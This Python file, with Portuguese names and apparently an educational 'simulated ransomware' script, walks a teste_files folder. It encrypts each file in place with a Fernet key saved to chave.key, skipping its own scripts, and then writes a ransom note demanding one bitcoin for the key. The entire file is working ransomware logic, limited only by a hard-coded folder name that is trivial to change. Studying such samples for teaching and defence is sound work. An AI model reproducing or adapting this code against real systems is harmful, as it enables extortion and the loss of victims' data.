from cryptography.fernet import Fernet
import os

PASTA_TESTE = "teste_files"
ARQUIVO_CHAVE = "chave.key"
ARQUIVO_AVISO = "LEIA ISSO.txt"


# 1. Gerar uma chave de criptografia e salvar
def gerar_chave():
    chave = Fernet.generate_key()
    with open(ARQUIVO_CHAVE, "wb") as chave_arquivo:
        chave_arquivo.write(chave)


# 2. Carregar a chave de criptografia
def carregar_chave():
    with open(ARQUIVO_CHAVE, "rb") as chave_arquivo:
        return chave_arquivo.read()


# 3. Criptografar arquivos
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_criptografados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_criptografados)


# 4. Encontrar arquivos para criptografar
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome not in ("ransomware_simulado.py", "descriptografar.py") and not nome.endswith(".key"):
                lista.append(caminho)
    return lista


# 5. Mensagem de resgate (simulada)
def criar_mensagem_resgate():
    with open(ARQUIVO_AVISO, "w", encoding="utf-8") as f:
        f.write("[SIMULAÇÃO EDUCACIONAL]\n")
        f.write("Seus arquivos de teste foram criptografados.\n")
        f.write("Envia 1 bitcoin para o endereço X e envie o comprovante!\n")
        f.write("Depois disso, enviaremos a chave para você recuperar seus dados!\n")


# 6. Execução principal
def main():
    if not os.path.isdir(PASTA_TESTE):
        print(f"Pasta '{PASTA_TESTE}' não encontrada.")
        return

    if os.path.exists(ARQUIVO_CHAVE):
        print(f"A chave '{ARQUIVO_CHAVE}' já existe. Execute descriptografar.py antes de rodar novamente.")
        return

    arquivos = encontrar_arquivos(PASTA_TESTE)
    if not arquivos:
        print(f"Nenhum arquivo encontrado em '{PASTA_TESTE}'.")
        return

    gerar_chave()
    chave = carregar_chave()
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print(f"Simulação concluída! {len(arquivos)} arquivo(s) criptografado(s).")


if __name__ == "__main__":
    main()